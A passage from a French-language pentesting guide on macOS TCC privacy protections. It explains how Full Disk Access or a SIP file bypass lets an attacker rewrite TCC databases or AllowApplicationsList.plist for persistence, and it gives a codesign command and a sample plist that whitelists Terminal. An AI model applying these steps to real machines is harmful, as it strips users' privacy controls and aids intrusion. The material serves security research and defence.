Je ne pense pas qu’il s’agisse d’une véritable privesc, mais cette technique pourrait vous être utile : si vous contrôlez un programme ayant FDA, vous pouvez **modifier la base de données TCC de l’utilisateur et vous accorder n’importe quel accès**. Cela peut être utile comme technique de persistance, au cas où vous perdriez vos permissions FDA.

### **Contournement de SIP vers contournement de TCC**

La base de données **TCC** du système est protégée par **SIP**. C’est pourquoi seuls les processus disposant des **entitlements indiqués peuvent la modifier**. Par conséquent, si un attaquant trouve un **contournement de SIP** sur un **fichier** (c’est-à-dire qu’il peut modifier un fichier protégé par SIP), il pourra :

- **Supprimer la protection** d’une base de données TCC et s’accorder toutes les permissions TCC. Il pourrait, par exemple, abuser de l’un de ces fichiers :
  - La base de données TCC du système
  - REG.db
  - MDMOverrides.plist

Cependant, il existe une autre façon d’abuser de ce **contournement de SIP pour contourner TCC** : le fichier `/Library/Apple/Library/Bundles/TCC_Compatibility.bundle/Contents/Resources/AllowApplicationsList.plist` est une liste d’autorisation des applications nécessitant une exception TCC. Par conséquent, si un attaquant peut **supprimer la protection SIP** de ce fichier et y ajouter sa **propre application**, celle-ci pourra contourner TCC.\
Par exemple, pour ajouter Terminal :

```bash
# Get needed info
codesign -d -r- /System/Applications/Utilities/Terminal.app
```

AllowApplicationsList.plist:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
	<key>Services</key>
	<dict>
		<key>SystemPolicyAllFiles</key>
		<array>
			<dict>
				<key>CodeRequirement</key>
				<string>identifier &quot;com.apple.Terminal&quot; and anchor apple</string>
				<key>IdentifierType</key>
				<string>bundleID</string>
				<key>Identifier</key>
				<string>com.apple.Terminal</string>
			</dict>
		</array>
	</dict>
</dict>
</plist>
```

### Contournements de TCC


{{#ref}}
macos-tcc-bypasses/
{{#endref}}



## <span class="translation-source-anchor" id="references"></span>Références

- [1] [Plongée en profondeur dans macOS TCC.db - Blog de Rainforest QA](https://www.rainforestqa.com/blog/macos-tcc-db-deep-dive)
- [2] [maclTrack.command - script de suivi de com.apple.macl (Gist de brunerd)](https://gist.githubusercontent.com/brunerd/8bbf9ba66b2a7787e1a6658816f3ad3b/raw/34cabe2751fb487dc7c3de544d1eb4be04701ac5/maclTrack.command)
- [3] [Suivre et maîtriser com.apple.macl](https://www.brunerd.com/blog/2020/01/07/track-and-tackle-com-apple-macl/)
- [4] [Contourner les protections de confidentialité de macOS TCC, par accident et par conception](https://www.sentinelone.com/labs/bypassing-macos-tcc-user-privacy-protections-by-accident-and-design/)
- [5] [Modifier le répertoire personnel et contourner TCC, alias CVE-2020-27937](https://wojciechregula.blog/post/change-home-directory-and-bypass-tcc-aka-cve-2020-27937/)
- [6] [Injection SQL dans TCC : et pourquoi ce n'était (probablement) pas un risque de sécurité (cette fois)](https://wts.dev/posts/tcc-sql-injection/)
- [7] [Emplacement et acquisition de TCC.db sur macOS](https://www.tccparser.com/en/blog/tcc-db-location-acquisition)
- [8] [Configurer l'App Sandbox de macOS](https://developer.apple.com/documentation/xcode/configuring-the-macos-app-sandbox)
- [9] [Droit d'accès à la caméra](https://developer.apple.com/documentation/bundleresources/entitlements/com.apple.security.device.camera)
- [10] [Réglages de la charge utile de gestion des appareils Privacy Preferences Policy Control pour les appareils Apple](https://support.apple.com/guide/deployment/privacy-preferences-policy-control-payload-dep38df53c2a/web)
- [11] [Analyse d'une intrusion sur macOS, de l'appât à la compromission](https://www.microsoft.com/en-us/security/blog/2026/04/16/dissecting-sapphire-sleets-macos-intrusion-from-lure-to-compromise/)

{{#include ../../../../banners/hacktricks-training.md}}
